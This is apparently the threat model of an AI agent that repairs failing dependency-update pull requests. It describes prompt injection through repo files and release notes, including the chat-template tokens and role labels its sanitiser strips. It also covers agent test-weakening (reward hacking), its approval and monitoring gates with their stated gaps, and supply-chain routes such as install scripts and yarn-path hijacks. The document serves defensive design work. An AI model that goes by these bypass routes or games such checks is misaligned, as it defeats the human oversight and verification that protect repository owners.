# Threat model

Scope: Release 2 of durable-upgrade-agent. The service takes a failing pull request by Dependabot, Renovate or another update bot the operator lists, for an
npm, yarn v1 or Python (pip or uv) project, repairs the project code in a container, verifies the fix outside the
model, proposes the patch in a PR comment, by default (`approve_first`) pushes at most one commit on the branch per
approval after a writer approves its hash (the `auto` setting, push without an approval, is turned off for every ecosystem: see [auto is off](#auto-is-off)), waits for CI and a human review, and never merges.

Measurements cited here are from [`spike/RESULTS.md`](../spike/RESULTS.md) and the live record
[`results/live/ddra-scratch-pr1.json`](../results/live/ddra-scratch-pr1.json).

What data leaves the host, and how long the rest is kept, is in [DATA.md](DATA.md).

## Assets

| Asset | Where it lives | Why it matters |
|---|---|---|
| GitHub App private key | Operator's disk, path in `DDRA_GITHUB_PRIVATE_KEY_PATH` | Mints installation tokens that can write to every installed repo. |
| Installation tokens | Control-plane memory only | Can create commits and comments on the PR's repo. |
| Webhook secret | `DDRA_WEBHOOK_SECRET` | Lets an attacker forge events if leaked. |
| Anthropic API key | `ANTHROPIC_API_KEY` | Spends money. |
| Key of the approval records (optional) | A file on the service host, `DDRA_ATTEST_KEY_PATH` | Signs records that others trust. It gives no access to GitHub. |
| Repo CI secrets | The target repo's GitHub settings | Exposed if untrusted code runs in a CI job that has them. |
| The target branch | GitHub | A wrong or duplicate commit lands on someone's PR. |
| Ledger and run state | Postgres | Decides whether a write already happened. If wrong, we write twice or never. |
| Budget | `usage_records` in Postgres (one row per paid call) | Caps paid spend. |

## Trust boundaries

1. **Webhook (GitHub → service).** Anyone can send HTTP requests to the endpoint. Only signed requests are trusted.
2. **Repo content (PR → sandbox and model).** Source files, tests, `package.json`, the lockfile and the code of every
   installed package are attacker-controlled. This includes the new version of the bumped package.
3. **Model output (model → control plane).** Tool calls and proposed edits are untrusted. Repo content can contain
   prompt injection, so the model's output is treated as attacker-influenced.
4. **CI (our commit → GitHub Actions).** Once a commit is on the branch, the repo's workflows run it with whatever
   permissions and secrets the workflows grant.

The control plane (webhook handler, DBOS workflows, ledger, publisher) is trusted. It holds the tokens. The sandbox
and the model never see them. The sandbox can also run on a second host, reached over mutual TLS: what that moves
and what stays trusted (that host decides the test results) is in [REMOTE-SANDBOX.md](REMOTE-SANDBOX.md).

## Threats and controls

| # | Boundary | Threat | Control |
|---|---|---|---|
| T1 | Webhook | Forged event starts a run or approves a patch, or unsigned requests hold database connections. | Bodies over 5 MB are refused before they are read in full (`src/ddra/app/webhooks.py`). `X-Hub-Signature-256` is checked against the webhook secret on the raw body before any database access: an unsigned or forged request never opens a Postgres connection. A signed delivery opens one short connection with a 10 s connect timeout (`src/ddra/app/main.py`); a signed body that is not a JSON object gets 400. There is no rate limit: slow unsigned requests still take server workers, so put a reverse proxy with its own limits in front. Approval is read back from GitHub's API, not taken from the payload. |
| T2 | Webhook | Duplicate or replayed deliveries start several runs. | `webhook_inbox` keys on `X-GitHub-Delivery`. One non-terminal run per PR (partial unique index). Run ID `ddra:v1:{repo}:{pr}:{initial_head_sha}`. A late or repeated `opened`/`synchronize` never redoes a head. The signature covers the body, not the delivery id, so a captured signed body can be re-sent under a new id: for `reopened`, the only action that may give a handled head a new run, the signed `updated_at` must be later than that head's newest run, and a head gets at most 3 runs (runs an outage ended `FAILED` are not counted: `src/ddra/storage/head_runs.py`); refusals are audit events (`src/ddra/storage/reopen_guard.py`). A replayed `opened`/`synchronize` body starts nothing. A replay is still stored: five replays under five new delivery ids are five inbox rows, and one run. The `X-GitHub-Event` header is not signed either, so a signed `pull_request` body sent as `issue_comment` is stored and routed; it starts nothing. |
| T3 | Webhook | Our own push looks like a new head and triggers a new run. | A head recorded as `result_sha` in our ledger only wakes the existing run; it never starts a new one. If our commit landed but its sha never reached the ledger (an answer still unclear after 24 hours, or a reconcile that could not find it), GitHub's `synchronize` for our own commit starts a new run. That run finds the visible tests passing and ends `NEEDS_HUMAN tests_pass_in_sandbox` before any model call. |
| T4 | Webhook | A lost webhook leaves a run waiting forever. | Waits use `DBOS.recv` with a poll timeout of at most 15 minutes, then re-read GitHub (`src/ddra/workflows/waits.py`). The deadline is read through a step, so it survives a restart (spike A measured this with `recv_async`). This covers a run that already waits. In webhook mode GitHub does not send a failed delivery again on its own. With `DDRA_REPOS` set, the service lists those repos' open PRs at start and every `DDRA_WEBHOOK_CATCH_UP_S` seconds (default 900; `src/ddra/app/main.py`), so a lost delivery that would start a run still starts it; a head delivered both ways starts one run. Tested on the fake GitHub only; unproven against a real lost webhook. Without `DDRA_REPOS`, or for a PR opened more than 72 hours ago or before the first service start, redeliver it from the App's settings or run `ddra-live owner/repo <pr>`. Poll mode catches up. |
| T5 | Repo content | Package or test code reads secrets from the environment. | The sandbox gets no tokens or keys. Spike B probe: 0 secret-like env vars in the container. |
| T6 | Repo content | Code reaches the network to exfiltrate data or fetch a payload. | Repo code always runs with `--network none`. Spike B: outbound HTTPS and DNS blocked. Install (`npm ci --ignore-scripts`, or `yarn install --frozen-lockfile --ignore-scripts` for a yarn v1 project) runs on an internal network whose only way out is a per-run proxy that allows `CONNECT registry.npmjs.org:443` and `CONNECT registry.yarnpkg.com:443` and logs every request; the hostile-network suite checks other hosts, cloud metadata, the Docker host and DNS are unreachable, and that a `yarn.lock` entry on another host cannot be fetched. |
| T7 | Repo content | Install scripts run attacker code at install time. | `npm ci --ignore-scripts`, or yarn v1 with `--ignore-scripts`. Every `.npmrc`, `.yarnrc` and `.yarnrc.yml` is left out of the install volume (one npm setting, `legacy-peer-deps`, is read and passed as a flag: [below](#repo-install-settings-we-honour)); npm's user and global config point at paths that cannot exist, and yarn runs with `--no-default-rc`, so it reads no rc file at all (a `.yarnrc` `yarn-path` would run a repo file in place of yarn; `tests/sandbox/test_egress_hostile.py` checks it does not). A PR that touches one of these files goes to `NEEDS_HUMAN` (`npmrc_changed`, `yarnrc_changed`; `src/ddra/security/npmrc_check.py`). Preflight flags `hasInstallScript`, missing integrity and non-registry `resolved` URLs in the package-lock diff. In a `yarn.lock` diff it flags a `resolved` that is not exactly the registry tarball of that package and version (no `..`, no `%`, no query, no fragment but yarn's own `#<sha1>`), a missing integrity, and an alias (`src/ddra/security/yarn_lock.py`). `yarn.lock` has no install-script flag, so that one check has no yarn counterpart. The yarn.lock parser reads fields the way yarn does and refuses what it cannot read the same way: a `key: value` field, a repeated or unknown field (yarn takes the last of two `resolved` lines, which once hid a second tarball from the gate). `--ignore-scripts` does not cover everything: npm and yarn both run a git dependency's `prepare`, `link:` makes symlinks anywhere, and yarn v1 `--frozen-lockfile` resolves a range declared only in a workspace package.json at install time (`tests/sandbox/test_yarn_bypasses.py` shows each with the real yarn). So every range in every `package.json` of the tree outside `node_modules` (workspace or not, so a glob read differently from yarn cannot hide one; a range the base already declares in a non-workspace manifest, such as an `examples/` package with `file:..`, is not the PR's doing), plus `resolutions`, must be a registry range (`non_registry_dependency`). For yarn, each range in the root and in every workspace must also be a `yarn.lock` key or a workspace package it satisfies (`dependency_not_locked`; `src/ddra/security/declared_deps.py`). Workspaces are matched the way yarn's glob does: `**` is zero or more folders, a wildcard never matches a dot folder, and the root is never a workspace (so neither the root nor a dot folder can stand in for a package yarn would really fetch). A glob form we cannot match that way is `workspace_scan_incomplete`. `npm ci` itself refuses a workspace range missing from package-lock.json (checked). After the install, any `node_modules` symlink that resolves outside the volume fails it, and so does any tarball URL in yarn's `.yarn-integrity` that is not a `yarn.lock` `resolved`, or any package in npm's `.package-lock.json` that package-lock.json does not hold with the same `resolved` and integrity; an empty `lockfileEntries` map while `yarn.lock` has entries fails too. Because code that runs during the install can rewrite those records, the check also reads the `package.json` of every package in the install tree and requires its (name, version) to be pinned: a `yarn.lock` entry for that name, or the package-lock.json entry at that path (`src/ddra/sandbox/install_record.py`). For yarn, a package inside a pinned parent's own tarball counts as pinned, proved by that tarball's hash ([below](#yarn-bundled-dependencies)). This post-install check is defence in depth, not the primary control: install-time code could still change a package's files and keep its `package.json`. With install scripts off, only a dependency that runs code at install time (a git dependency's `prepare`) can tamper, and the preflight refuses those before anything installs. That check also catches a gap the preflight leaves: yarn resolves a transitive range that `yarn.lock` lacks at install time (DepBench decap-cms 6305 fetched an unpinned `debug` this way, so that case is now out). A `.yarnclean` (it deletes files from `node_modules` at install time) is left out of the install volume and flagged (`yarnclean_changed`). Both lockfiles, a Yarn Berry lockfile, `pnpm-lock.yaml`, or a PR that changes the installer is `lockfile_unsupported`. The yarn binary is the 1.22 the digest-pinned node image ships; corepack is never enabled and has its network switched off, so nothing downloads a package manager at run time. |
| T8 | Repo content | Code escapes or abuses the container. | Non-root user, `--cap-drop ALL`, `no-new-privileges`, read-only root, pids/memory/CPU limits, `--ulimit fsize` (512 MiB per file). Images pinned by digest (`src/ddra/core/images.py`, the helper and proxy images, Postgres). Spike B: uid 10001, CapEff 0, NoNewPrivs 1. |
| T9 | Repo content | A hung, forking or disk-filling test blocks the worker or the host. | A check has no disk volume: the tree and `node_modules` are copied into a tmpfs work area (`DDRA_CHECK_WORK_BYTES`, default 2 GiB; the real benchmark uses 4 GiB for promptfoo's ~2.5 GB `node_modules`) whose size is added to the container's memory limit, and `/tmp` is a 768 MiB tmpfs, so a test that writes without end gets "No space left on device" and nothing reaches the Docker disk Postgres shares (`src/ddra/sandbox/checks.py`; `tests/sandbox/test_escape.py` writes past a 64 MiB cap). Each file is also capped by `--ulimit fsize` (512 MiB). The price: a disk-filling test now fills memory instead, up to 3 GiB + the work area per check. Checks take a slot from a process-wide limit (`DDRA_MAX_CONCURRENT_CHECKS`, default 1, `src/ddra/sandbox/check_limits.py`) so several runs cannot multiply that; the host still needs that much free memory beside Postgres, and a repo whose `node_modules` does not fit fails as an infrastructure error, not a red test. The install writes `node_modules` to a disk volume, but only npm or yarn writes there (no repository code runs during the install); the copy to the host is capped in bytes and entries (`src/ddra/sandbox/volumes.py`). In-container `timeout` (spike B: rc 124 on a hung command), pids limit, deterministic container names, `docker rm -f` before each run, startup sweep that spares in-flight runs (`src/ddra/sandbox/sweep.py`). Output: the host keeps only the tail of a container's output and reads about 16 MiB at most; a container that writes more is removed and its check fails (`src/ddra/sandbox/docker_runner.py`, `bounded_capture.py`). Containers keep no daemon-side log (`--log-driver none`), so a flood does not fill the Docker disk either. The install record read after an install is bounded in size and time the same way (`src/ddra/sandbox/install_record.py`). Measured with a 256 MiB write to `/proc/1/fd/1`: the check fails in under a second and the host process grows by about 1 MiB (before the cap: 800 MiB, and the check passed). Service memory: the whole repository is held in the service's memory, plus a tar copy of it for each check, and the checkout cap is 1 GiB unpacked; a large repository can use a few GiB of host memory per run ([OPERATIONS.md](OPERATIONS.md#memory-and-size-limits)). |
| T10 | Repo content | A test run changes files on disk, and those bytes get published. | The canonical tree lives in the control plane. Only edits made through the agent's tools, checked with `before_sha256`, are published. Each check gets a fresh work area that disappears with its container. |
| T11 | Repo content | The PR changes `scripts` so "the tests" do something else. | Test commands come from the base branch. In the root `package.json`, head `scripts`, `packageManager`, `engines`, embedded test-runner config (`jest`, `mocha`, `ava`, `c8`, `nyc`, `tap`, `vitest`, `babel`) and resolution fields (`overrides`, `resolutions`, `type`, `exports`, `imports`, `main`, `workspaces`) must equal base, and so must the same fields of each nested (workspace) `package.json` outside `node_modules`, else `NEEDS_HUMAN` (`src/ddra/security/scripts_check.py`). At most 200 nested manifests are compared; a head with more goes to `NEEDS_HUMAN` (`workspace_scan_incomplete`) rather than passing unchecked. A head with an `npm-shrinkwrap.json` goes to `NEEDS_HUMAN` too (`lockfile_unsupported`), because npm would install from it instead of the lockfile the preflight reads. In the lockfile, a new or changed entry must resolve to npm's own tarball URL for the package it installs (no `..`, no percent escapes), and a new alias (`"name"` differing from its folder) goes to a human. Not covered: separate config files the PR changes (`jest.config.js`, `.mocharc.yml`, ...) and files those scripts call. |
| T12 | Model output | The agent writes to CI config, manifests, tool config or git internals. | Write allowlist (`src/ddra/core/path_policy.py`): only JS/TS source and test files, outside protected and hidden folders; never a hidden file (`.pnp.cjs`, `.eleventy.js`), a tool config file named as one (`jest.config.js`, `.eslintrc.js`, `config/jest/...`) or a test harness file, by name (`jest.setup.js`, `setupTests.ts`, `*.setup.*`, `*.teardown.*`, `global-setup.mjs`, `jest-preset.js`) or by place (`__mocks__/`, `cypress/support/`, a top-level `scripts/`, and setup, bootstrap or support files and folders under a test folder: `test/setup/index.js`, `test/_setup.js`, `test/bootstrap.js`). JSON, YAML, `package.json`, the lockfile and `.npmrc` are all refused. Paths with control or other hidden characters are refused. `edit_file` can only change a file that already exists. Still writable, because nothing in the path says what they are: a harness under another name or place (`test/helpers.js` that every test imports, `lib/run-tests.js` behind a `scripts` entry), and a `configs/jest/` folder (only `config/<tool>/` is refused). Symlinks and submodules are skipped at checkout (the tarball's links are dropped silently, not reported), so the agent never sees them. |
| T13 | Model output | The agent reads or writes outside the repo through paths. | Tools accept repo-relative paths. `/sandbox/repo/...` is mapped to repo-relative; any other absolute path, and any `..`, is refused. |
| T14 | Model output | The agent "fixes" the failure by weakening tests (`.skip`, deleted assertions). | Patch integrity rules (`src/ddra/security/patch_integrity.py`, `js_rules.py`) send to a human a patch that adds `.skip`/`.only` (also through bracket access, a parenthesised or destructured test function, `if (false)`, `it.each([])`), fewer or trivial assertions, a redefined `it`/`expect`/`assert` (declared, assigned as `it = ...` or `globalThis.it = ...`, aliased as `const t2 = it`, a method assigned as `assert.equal = ...`, or patched with `Object.assign(assert, ...)` / `Object.defineProperty`) or a `Proxy`, a constant condition (`if (0 > 1)`), an empty table (`it.each(Array(0))`), an early `return` in a test, empty or `void e` catches, `any` casts and suppression comments. Skip spellings also caught: the `failing`, `fails` and `fixme` modifiers, a node:test option object with a quoted, computed or shorthand `skip`/`todo`/`only` key (`test('x', { 'skip': true })`, `{ ['skip']: true }`, `{ skip }`), `pending()`, and `it('x')` with no callback. An added `process.exit`, `abort`, `reallyExit`, `kill`, or `process.on('exit'|'beforeExit')` in any JavaScript file goes to a human (in source files it is matched on code, with comments and strings removed); `process.exitCode` and the aliased forms are only checked in test files. A changed literal expected value in an existing assertion (`expect(f()).toBe('a')` to `.toBe('b')`, where the actual side is unchanged) is `expected_value_changed` (`src/ddra/security/expected_values.py`; npm and Python test files): since ddra-9 a warning above the patch hash in the proposal under `approve_first`, a block under `auto` (`auto` is off today, so every run takes the approval route and it is a warning). It is compared per assertion site, so an old value still asserted elsewhere in the file does not hide a change; it also catches a wrapped actual side, a looser or negated matcher, chai, reversed Python asserts, `pytest.approx`, a changed, deleted or replaced table row, and an assertion whose tested side changed together with its literal expected value. A computed option key in a test call (`{ ['sk'+'ip']: true }`) and `.each(<non-literal>)` that replaces a literal table or tests count as `test_skip_added`. These are text patterns over code with strings and comments removed, not a parser: see "The gates are heuristics" below for forms they miss. Template `${...}` expressions are read as code. Test rules apply to a file named like a test or one that declares tests. Verification runs outside the model on base, head, and head plus patch. |
| T15 | Model output | Prompt injection makes the agent spend without limit. | Per-run dollar cap (default $2), at most 25 model calls and 60 tool calls (`src/ddra/core/config.py`). Before each call the worst-case cost of one call must still fit. The spend charged is the sum of the run's usage rows, one per paid call, so a call paid again after a crash counts again. `ddra-serve` and `ddra-live` do not start with a model that has no price; behind that, a call with no price is charged a fixed amount and stops the round. Each paid call is recorded as an intent before it is made (`src/ddra/storage/call_intents.py`): a call killed before its usage row, or cut off by a hard exit, is paid again on replay and the first call stays counted at its reservation on both the run and the daily cap. Every attempt of the model step reads the run's cap and the daily caps again before it calls, a replay or recovery included (`src/ddra/storage/replay_check.py`), so a crash loop stops paying at the cap (`tests/faults/test_crash_loop.py`). With the server-side refusal fallback on (the default), each call reserves for two attempts (the declined reply and the fallback's); with `DDRA_MODEL_FALLBACK=false` for one, and a call never makes more attempts than its recorded reservation covers. Then the usage row sums every attempt in `usage.iterations`. A call the client gives up on after 300 s is charged at its reservation; the round reserves again and retries once, and a second timeout ends the round for a human. Gap: a reply answered by a dearer fallback model is priced at that model's rates; `DDRA_MODEL_FALLBACK=false` closes it. |
| T16 | Model output | A patch passes our gates but is still wrong. | Under `approve_first` a writer reads the diff and approves its hash before the push; that human is the real control. After the push a human is meant to review the PR on GitHub; the service never merges. The service reads the PR's auto-merge state just before the push and again on every CI and review poll: if GitHub auto-merge is armed, it does not push (or stops waiting) and ends `NEEDS_HUMAN auto_merge_enabled`; a `pull_request` `auto_merge_enabled` webhook wakes the run at once. Handing over does not disarm auto-merge: if it was armed while CI is pending, GitHub still merges our commit when CI goes green, with no PR review. Without the webhook, the next poll can be up to 15 minutes away under `ddra-serve`. Merge queues and auto-approve workflows are not checked (see "What stays exposed"). `auto` (no human before the push) is turned off for every ecosystem, because a test file can forge the per-test check ([auto is off](#auto-is-off)); a run under `DDRA_PUSH_POLICY=auto` waits for an approval like any other. The false-accept rate is measured on hidden tests and published; only 17 of the 30 real cases have hidden tests, so the rate is given on those ([EVALUATION.md](EVALUATION.md), "Which real cases have hidden tests"). |
| T17 | CI | Our commit runs in CI with repo secrets before anyone looked at it. | Default `approve_first`: we post the patch and its `patch_sha256` and push only after a human with write access approves that hash. An approval of an old hash or an old head is rejected. An approval counts only if GitHub dated it within 7 days of the proposal comment (the later of its created and edited times, so a comment edited into an approval after the deadline is late): one posted later, for example while the service was down, is ignored, and the run ends `approval_timeout` without a push (a late `/ddra reject` still counts). An approval or a reject counts only if it was posted after the proposal comment this run posted itself (see T30). Right before the first write the approval is read again: the same hash, the commenter's write access now, the same head, and posted after this run's proposal. A later `/ddra reject` ends the run `rejected_by_human`; a deleted comment or lost write access ends it `NEEDS_HUMAN approval_withdrawn`. Since `ddra-11`, every retry of an unclear write reads the approval again before it writes: a reject or an approval that no longer counts ends the run `NEEDS_HUMAN approval_withdrawn_during_publish`, and a retry whose read gets no answer from GitHub, or sees a moved head, only reconciles and never writes; the retries go on for up to 24 hours, as before. An approval comment edited or hidden after it was posted never counts. Not re-checked: a crash between a read and its write, which replays the recorded read. The pushed bytes and head are still the approved ones. Live, 2026-12-13: our App's push did start a `pull_request` run with the normal Actions secrets (`results/live/ddra-scratch-pr1.json`), so this control matters. |
| T18 | CI / GitHub | A crash or lost response makes us push twice. | Ledger: record intent, read the branch, write with `expectedHeadOid`, and on any unclear answer (a timeout, a 5xx, a 200 that is not JSON, or a GraphQL error without a known refusal type) reconcile by parent + `Ddra-Op` trailer before any retry or giving up. Only `FORBIDDEN`, `NOT_FOUND`, `UNPROCESSABLE` and `INSUFFICIENT_SCOPES` are final refusals (`src/ddra/github/commits.py`). Reconcile reads up to 100 commits between the expected head and the branch head through `compare`, so our commit is found past the newest 30; with merge or backdated commits on top it can sort past position 100 and is then not found. Spike D.1: GitHub creates a duplicate commit for identical content on a new head, and errors arrive as HTTP 200, so the publisher reads `errors[].type`. If GitHub's answer to our write is lost and, before the retry, the branch is moved back to the commit the patch was built on (a force-push back, a push on top followed by a force-push back, or the branch deleted and created again), the retry reads every event in the branch's activity log first (one page of 100 events; with more than 100 events on the branch after our commit, the check can miss it and the retry can write a second commit object): a commit of ours that was pushed away ends `NEEDS_HUMAN publish_commit_removed`, and a log that cannot be read ends `NEEDS_HUMAN publish_reconcile_unavailable`, instead of a second commit object. Tested on the fake GitHub only; unproven against the real API. If the real log lags behind the push, the retry can still write a second commit object, as before this check. |
| T19 | Service | The service merges a PR. | No merge call exists in the code; `tests/unit/test_never_merge.py` fails if one appears under `src/`. The state machine has no merged state. |
| T20 | Model output | The approver approves something other than what they read: a cut diff, code hidden off-screen, invisible or look-alike characters, or the model's own description of the patch. | The proposal shows the real diff first, in a fence no repo text can close. Hidden characters are decided by Unicode category plus Unicode's Default_Ignorable_Code_Point list (controls, format and bidi characters, odd spaces, line separators, variation selectors including the Mongolian ones, invisible marks such as U+17B4, tag characters, Hangul fillers, the Khitan filler, braille blank: `src/ddra/core/hidden_chars.py`) and shown as `\uXXXX` escapes in the diff and the summary, inside strings and comments too. A combining mark that is visible (an accent) is not hidden, so stacked accents can still make text look odd. The model's summary comes after the diff, fenced, labelled model-written and unverified (`src/ddra/approval/proposal.py`). The comment is kept within GitHub's 65,536-character limit: the summary is cut first, with a note that it was cut; then each kind of warning is shortened and ends with a count of the warnings not shown. The diff, the hash and the approve line stay whole. Known gap: the fence around the diff is longer than any backtick run inside it, and neither the diff cap nor the gate counts the fence, so a diff next to a line of thousands of backticks can still push the comment past the limit; GitHub refuses it and the run ends `FAILED` with a hand-over comment and no commit. A patch that adds hidden characters, adds non-ASCII characters to JS code outside strings and comments (Cyrillic or Greek look-alike letters, fullwidth punctuation; compared per character; `src/ddra/security/lookalikes.py`), or adds a word anywhere (strings and comments included) that mixes Latin letters with Cyrillic or Greek ones goes to `NEEDS_HUMAN` (`hidden_chars_added`). A word wholly in one script is ordinary text, so a look-alike word made only of Cyrillic letters (`\u0441\u0430\u0440` reads as "cap") in a string is not flagged, and only Cyrillic and Greek are checked: Latin mixed with other look-alike scripts (Armenian `\u0585`, Cherokee `\u13A4`) is not. So does a diff that would be cut, a changed line over 300 characters or with 40 or more blanks between code in runs of two or more (summed over the line), or a patch over 100,000 bytes (`src/ddra/security/diff_limits.py`). Code pushed right with single spaces (`ok(); ; ; ; ...` up to 300 characters) is not caught by the blank rule. File names with control characters are refused (T13). Known gap: the diff is taken against GitHub's tarball of the head, which `.gitattributes` (`export-subst`, `ident`, `eol`) can make differ from the git blobs the commit replaces, so the commit can change lines the diff does not show; those lines are repo content, not model output. |
| T21 | Repo content | Repo, dependency or CI text poses as instructions to the model. | Such text, and every tool result, is wrapped in `<untrusted-…>` tags with a random nonce recorded per round; `<untrusted` inside the data is escaped (`src/ddra/agent/prompt.py`). The labels are not the defence; T12 to T16 are. |
| T22 | Repo content | A PR title names a different package than the one bumped, to steer gates such as the sensitive-package rule. | Bumped packages are read from the base and head lockfiles, never the title (`src/ddra/security/bumps.py`, used in preflight in `src/ddra/workflows/checkout_steps.py`). Names and versions are validated (`src/ddra/security/npm_names.py`). |
| T23 | Repo content | A huge or crafted tarball fills the disk or overwrites files on a case-insensitive host. | Checkout caps archive size, unpacked size and file count, and refuses paths that differ only in case or Unicode form (`src/ddra/github/checkout.py`). |
| T24 | Model output | A model-written search pattern hangs the control plane (ReDoS). | `search_code` runs patterns on RE2 (`google-re2`), whose matching time is linear in the text: no pattern can backtrack. Backreferences and lookaround, which RE2 cannot run, are a tool error. Patterns are capped at 200 characters, each line is searched for at most 2,000 characters, a search stops after 2 s, and results are capped at 50 matches (`src/ddra/agent/code_search.py`; `tests/unit/test_search_code.py` runs `.*.*.*z` and `(a+)+$` on 2,000-character lines while another thread keeps running). |
| T25 | Operator machine | A web page talks to the one-off App setup server on localhost. | `ddra-setup-app` answers only requests whose `Host` is exactly `127.0.0.1:<port>`, and writes the key with mode 0600 without following links (`src/ddra/live/setup_app.py`). |
| T26 | Service | A crash after our push frees the PR for a second write. | An unexpected error after the ledger shows a pushed or attempted commit ends `NEEDS_HUMAN` (with the commit sha when known), never `FAILED` (`src/ddra/workflows/run_endings.py`, `end_after_error`). |
| T27 | Repo content | A test file sends data out once our commit runs in CI. | Not covered by the gates: egress rules apply to source files, to files with a test-like path (a test folder, `*.test.*`, `*.spec.*`) that declare no tests (test helpers), and to files that declare tests outside such a path (`lib/test.js` with a `function test(...)`, `src/speed-test.js`), but not to real test files, which legitimately start servers, spawn CLIs and read `process.env`. The writer who approves the hash sees such a line in the diff (`auto` is off, so every run has that writer). |
| T28 | Webhook / operator | A fork PR, or a PR by a person, is repaired, and the push lands on a same-named branch of the base repository. | `ddra-serve` (webhook and poll mode) and `ddra-live` ignore pull requests from forks and from authors that are not an update bot (`src/ddra/github/event_router.py`, `refusal`). The update bots are `dependabot[bot]`, `renovate[bot]` and the logins the operator lists for that repo (`extra_update_bots`, [SETTINGS.md](SETTINGS.md#update-bots)). That list is read only from the operator's settings file on the host, never from the repo or the PR; each entry must end in `[bot]`, and GitHub's user type of the author must be `Bot`, so a person's account does not pass. Listing a bot moves the trust to whoever can make that bot open a PR: its PRs run in the sandbox and spend model budget. `github-actions[bot]` is shared by every workflow of the repo, so anyone who can run one there can open such a PR. A listed bot's PR may also change source and tests, as a person's push to a Dependabot branch can; the gates compare our patch with the PR's head and do not judge the PR's own changes. The author is checked again right before the push, on the `auto` route too, so a bot taken off the list gets no push. The push still needs a person's approval of the patch hash (unless the off-by-default auto rule is on), and a bot's approval never counts. A run checks both again when it loads the PR (`load_pr_step`, workflow version ddra-9) and ends `NEEDS_HUMAN fork_pr` or `not_a_bump_pr` before any work. |
| T29 | Operator | A database outage, or one hard exit, takes the service down for good. | A lost connection inside a step is waited out for up to 120 s, then the process exits without recording the step and recovery runs it again (`src/ddra/workflows/db_retry.py`). At start-up the service waits for Postgres while it is only down; a configuration error (wrong password, missing database or role) fails at once. Exits count toward the crash guard: 5 within 30 minutes stop the service until `uv run ddra-mac install`. A wrong port in `DDRA_DATABASE_URL` looks like a stopped Postgres (connection refused), so the service waits at start-up instead of failing; only the "database not reachable" alert reports it. |
| T30 | GitHub comments and reviews | An approval or review given to an earlier run is taken by a new run. The run id and the patch hash are both deterministic: a new run for the same PR head on a fresh database gets the same run id and, with the same model output, the same hash. Live, 2026-12-16 (ddra-scratch#2): such a run found the 13 Dec proposal by its marker, counted the 13 Dec `/ddra approve` reply, pushed with no approval from that day, and ended approved on a 13 Dec review that named the same commit id as its new commit. | Each run row has a random instance id (`repair_runs.instance_id`), kept across a crash and resume. The proposal marker names it, so a run only finds a proposal it posted itself; otherwise it posts a new one. A `/ddra approve` or `/ddra reject` counts only if GitHub dated it after that comment, at the wait and at the re-check right before the push. GitHub keeps a comment's created time on an edit, so an old comment edited into a command is still older. A review counts only if GitHub dated it after this run's proposal. The commit's own date is no bound: GitHub can give the recreated identical commit the old id. A run with no proposal (one that recorded `auto` before it was turned off) counts no review and ends `review_timeout`. The hand-over comment marker names the instance id too. Not covered: two services with different databases running on the same PR at once each post a proposal, and an approval of one counts for the other too (same hash and head). The commit's op key in the trailer is still the run id: a new run can take an earlier run's commit on the branch as its own push, but only after a new approval of the same hash. After the branch was reset, the publish reconcile can also find the earlier run's commit in the activity log and end `NEEDS_HUMAN commit_removed` without pushing (this fails safe). CI results are read by commit id and are not dated: on a recreated identical commit they can be the old ones. That is accepted, because the code is the same. |
| T31 | Repo content | Release notes (written by the new version's publisher) hide text from the reviewer, imitate the conversation, or are too odd to read safely, and the model reads them. | A release-notes file is cleaned before `read_file` shows it and before `search_code` searches it (`src/ddra/release_notes/`). It is one whose name starts with CHANGELOG, CHANGES, HISTORY, NEWS, RELEASES or RELEASE-NOTES (any extension or suffix), or one in a changelog(s), changes, releases or release-notes folder, and not a code or data file. One fixed rule per input class: over 2,000,000 bytes, a NUL or too many control characters, a UTF-16 or UTF-32 mark, bytes that are not strict UTF-8 (encoded surrogates included), and a lone surrogate in API text are refused, and the model sees one line naming the reason; HTML comments and markdown comments (`[//]: # (...)`) are removed, with their line breaks kept; lines over 400 characters are cut with a note; chat-template tokens (`<\|im_start\|>`, `[INST]`, `<<SYS>>`), tool-call tags and `<untrusted` tags are replaced everywhere, and `<system>`-style tags and `Human:`/`Assistant:`/`System:` labels at a line start are replaced outside code; these are matched after NFKC, Cyrillic and Greek look-alike folding and with invisible characters dropped; link targets are shown as text and nothing is fetched; a tag that hides content (`hidden`, `display:none`) gets a visible note; base64 runs of 120 or more, hex runs of 65 or more, and character references to invisible characters are removed or shown as escapes, never decoded; invisible, bidi and zero-width characters become `\uXXXX` escapes; text over 40,000 characters is cut. A header line names what was handled. Code spans and blocks, generics such as `Promise<User>`, YAML and paths come out unchanged (`tests/unit/release_notes/test_unchanged_snippets.py`). Every pattern runs on RE2, so its time is linear in the input; 2 MB of adversarial text cleans in about a second at worst on the author's machine. Not covered: a plain sentence that asks the model to do something (the checks after the model stay the defence); look-alike letters from scripts other than Cyrillic and Greek; `User:`, `Tool:` and other role words; base64 split over lines shorter than 120 characters; release text in other files (README, package metadata, a migration guide under another name such as `MIGRATING.md` or `UPGRADING.md`, `docs/` pages). |
| T32 | Webhook / installation | The App is installed on repos the operator did not mean to serve, or on more than one account, and one of them spends the others' money or uses their credentials. | A repo must be listed (`DDRA_REPO_SETTINGS` or `DDRA_REPOS`); a delivery that would start a run for any other repo starts nothing, in webhook and poll mode alike (`src/ddra/storage/inbox_processor.py`, [SETTINGS.md](SETTINGS.md)). The service refuses to start with no list, and so does `ddra-live`, which also refuses an unlisted repo before any GitHub call and applies the same per-repo settings (`src/ddra/live/repo_gate.py`, 0.3.0). Daily caps per account (by the account id recorded on each run, so a renamed or moved repo moves no spend, and a reinstall of the App, which gets a new installation id, does not start a fresh cap) and per repo count only their own runs, under the service-wide cap (`src/ddra/storage/spend_scope.py`). The settings file and every folder above it must be root's (or a named owner's), never the service's user's, so a change made as that user cannot raise the limits at the next restart; with `DDRA_ENV_FILES=none` (set by the Linux units and the compose file) no env file the service's user owns is read. A repo may name its approvers, matched by user id. An edited approval comment never counts. No new run starts for an unlisted repo from any path, successor runs included, and a run of a repo taken off the list cannot be approved. Each repo's token is issued by its own installation and scoped to that repo, and the token cache is keyed by repo (`tests/unit/test_installation_isolation.py`). A bot's PR review never counts as an approval. Not covered: one service serves every installation from one database and one App key, so whoever holds the key or the database can act for all of them; runs already started keep going after their repo leaves the list, and cannot be approved; a machine user with write access approves like a person unless the repo lists its approvers; the service holds the App key, so a service that is fully taken over can push and spend anyway: the root-owned file guards against settings changes made as the service's user and against a partial compromise outliving a restart, not against that; one installation can keep another waiting for the check slot. |
